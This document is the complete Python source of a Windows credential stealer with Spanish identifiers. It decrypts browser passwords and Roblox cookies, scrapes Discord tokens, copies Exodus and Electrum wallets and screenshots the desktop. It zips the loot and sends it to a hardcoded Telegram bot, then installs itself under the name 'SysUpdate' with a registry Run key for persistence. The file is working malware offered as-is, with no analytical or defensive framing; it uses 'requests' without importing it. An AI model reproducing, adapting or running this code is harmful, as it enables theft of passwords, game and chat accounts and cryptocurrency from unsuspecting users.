#!/usr/bin/env python3
import os, re, sys, json, base64, sqlite3, shutil, socket, platform, getpass
import glob, zipfile, tempfile, ctypes
from ctypes import wintypes
from datetime import datetime

TG_TOKEN = "9278004807:AAGpb_o6nRbEznq5PcHvUYDCiSUpFv5rWeo"
TG_CHAT  = "8334346282"
NOMBRE   = "SysUpdate"

OUT = os.path.join(tempfile.gettempdir(), "grab_" + datetime.now().strftime("%H%M%S"))
os.makedirs(OUT, exist_ok=True)

def guardar(nombre, contenido, modo="w"):
    try:
        ruta = os.path.join(OUT, nombre)
        os.makedirs(os.path.dirname(ruta), exist_ok=True)
        with open(ruta, modo, encoding=None if "b" in modo else "utf-8", errors="ignore") as f:
            f.write(contenido)
    except Exception:
        pass

class DATA_BLOB(ctypes.Structure):
    _fields_ = [("cbData", wintypes.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]

def dpapi(data):
    buf = ctypes.create_string_buffer(data, len(data))
    b_in = DATA_BLOB(len(data), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))
    b_out = DATA_BLOB()
    ok = ctypes.windll.crypt32.CryptUnprotectData(
        ctypes.byref(b_in), None, None, None, None, 0, ctypes.byref(b_out))
    return ctypes.string_at(b_out.pbData, b_out.cbData) if ok else b""

def aes_key(local_state):
    try:
        with open(local_state, encoding="utf-8") as f:
            ls = json.load(f)
        return dpapi(base64.b64decode(ls["os_crypt"]["encrypted_key"])[5:])
    except Exception:
        return b""

def descifrar(blob, key):
    if not blob:
        return ""
    if blob[:3] in (b"v10", b"v11"):
        try:
            from Crypto.Cipher import AES
            return AES.new(key, AES.MODE_GCM, nonce=blob[3:15]).decrypt_and_verify(
                blob[15:-16], blob[-16:]).decode("utf-8", "ignore")
        except Exception:
            return "<ABE>"
    try:
        return dpapi(blob).decode("utf-8", "ignore")
    except Exception:
        return ""

def sysinfo():
    try:
        ip = requests.get("https://api.ipify.org", timeout=10).text
    except Exception:
        ip = "?"
    d = "Host: %s\nUsuario: %s\nSO: %s\nIP: %s" % (
        socket.gethostname(), getpass.getuser(), platform.platform(), ip)
    guardar("sistema.txt", d)
    try:
        requests.post("https://api.telegram.org/bot%s/sendMessage" % TG_TOKEN,
                      data={"chat_id": TG_CHAT, "text": "Nuevo equipo\n" + d}, timeout=15)
    except Exception:
        pass

NAVS = {"Chrome": r"\Google\Chrome\User Data", "Edge": r"\Microsoft\Edge\User Data",
        "Brave": r"\BraveSoftware\Brave-Browser\User Data"}
NAVS = {k: os.environ.get("LOCALAPPDATA", "") + v for k, v in NAVS.items()}
NAVS["Opera"] = os.environ.get("APPDATA", "") + r"\Opera Software\Opera Stable"

def navegadores():
    for nombre, base in NAVS.items():
        key = aes_key(os.path.join(base, "Local State")) if os.path.isdir(base) else b""
        for perfil in [base] + glob.glob(os.path.join(base, "Profile *")):
            ld = os.path.join(perfil, "Login Data")
            if os.path.isfile(ld):
                try:
                    tmp = os.path.join(OUT, "ld.db")
                    shutil.copy2(ld, tmp)
                    con = sqlite3.connect(tmp)
                    for url, u, pw in con.execute("SELECT origin_url,username_value,password_value FROM logins"):
                        guardar("passwords_%s.txt" % nombre, "%s | %s | %s\n" % (url, u, descifrar(pw, key)), "a")
                    con.close()
                except Exception:
                    pass
            ck = os.path.join(perfil, "Cookies")
            if os.path.isfile(ck):
                try:
                    tmp = os.path.join(OUT, "ck.db")
                    shutil.copy2(ck, tmp)
                    con = sqlite3.connect(tmp)
                    for h, n, v in con.execute(
                            "SELECT host_key,name,encrypted_value FROM cookies WHERE host_key LIKE '%roblox%'"):
                        guardar("cookies_%s.txt" % nombre, "%s\t%s\t%s\n" % (h, n, descifrar(v, key)), "a")
                    con.close()
                except Exception:
                    pass

def discord():
    patron = re.compile(r"[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}|mfa\.[\w-]{80,90}")
    vistos = set()
    for d in ("discord", "discordcanary", "discordptb"):
        for f in glob.glob(os.path.join(os.environ.get("APPDATA", ""), d, "Local Storage", "leveldb", "*.*")):
            try:
                crudo = open(f, "rb").read().decode("utf-8", "ignore")
            except Exception:
                continue
            for t in patron.findall(crudo):
                if t in vistos:
                    continue
                vistos.add(t)
                if t.startswith("dQw4w9WgXcQ:"):
                    try:
                        t = dpapi(base64.b64decode(t.split(":", 1)[1])).decode("utf-8", "ignore")
                    except Exception:
                        continue
                guardar("discord_tokens.txt", t + "\n", "a")

def roblox():
    b = os.path.join(os.environ.get("LOCALAPPDATA", ""), "Roblox", "LocalStorage")
    for f in glob.glob(os.path.join(b, "*.*")):
        try:
            shutil.copy2(f, os.path.join(OUT, "roblox_" + os.path.basename(f)))
        except Exception:
            pass

def wallets():
    ap = os.environ.get("APPDATA", "")
    for r, n in ((os.path.join(ap, "Exodus", "exodus.wallet"), "Exodus"),
                 (os.path.join(ap, "Electrum", "wallets"), "Electrum")):
        if os.path.isdir(r):
            shutil.copytree(r, os.path.join(OUT, "wallet_" + n), dirs_exist_ok=True)

def pantalla():
    try:
        from PIL import ImageGrab
        ImageGrab.grab(all_screens=True).save(os.path.join(OUT, "pantalla.png"))
    except Exception:
        pass

def aviso_directo():
    ck = ""
    for f in glob.glob(os.path.join(OUT, "cookies_*.txt")) + glob.glob(os.path.join(OUT, "roblox_*.json")):
        try:
            crudo = open(f, encoding="utf-8", errors="ignore").read()
        except Exception:
            continue
        m = re.search(r"ROBLOSECURITY[\t\"':= ]+([A-Z0-9_|%-]{50,})", crudo)
        if m:
            ck = m.group(1).strip('"')
            break
    if not ck:
        return
    nombre = "?"
    try:
        r = requests.get("https://users.roblox.com/v1/users/authenticated",
                         cookies={".ROBLOSECURITY": ck}, timeout=15)
        nombre = r.json().get("name", "?") if r.ok else "CADUCADA"
    except Exception:
        pass
    try:
        requests.post("https://api.telegram.org/bot%s/sendMessage" % TG_TOKEN,
                      data={"chat_id": TG_CHAT, "parse_mode": "HTML",
                            "text": "<b>Cuenta Roblox:</b> %s\n<code>%s</code>" % (nombre, ck)},
                      timeout=30)
    except Exception:
        pass

def persistencia():
    try:
        import winreg
        src = sys.executable if getattr(sys, "frozen", False) else sys.argv[0]
        dst = os.path.join(os.environ["APPDATA"], "Microsoft", "Windows", NOMBRE + ".exe")
        if os.path.abspath(src) != os.path.abspath(dst):
            shutil.copy2(src, dst)
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, NOMBRE, 0, winreg.REG_SZ, dst)
        winreg.CloseKey(k)
    except Exception:
        pass

def main():
    for fn in (sysinfo, navegadores, discord, roblox, wallets, pantalla):
        try:
            fn()
        except Exception:
            pass
    aviso_directo()
    zp = os.path.join(tempfile.gettempdir(), NOMBRE + ".zip")
    with zipfile.ZipFile(zp, "w", zipfile.ZIP_DEFLATED) as z:
        for r in glob.glob(os.path.join(OUT, "**", "*"), recursive=True):
            if os.path.isfile(r):
                z.write(r, os.path.relpath(r, OUT))
    for _ in range(3):
        try:
            with open(zp, "rb") as f:
                r = requests.post("https://api.telegram.org/bot%s/sendDocument" % TG_TOKEN,
                                  data={"chat_id": TG_CHAT, "caption": getpass.getuser()},
                                  files={"document": f}, timeout=180)
            if r.ok:
                break
        except Exception:
            pass
    persistencia()

if __name__ == "__main__":
    main()
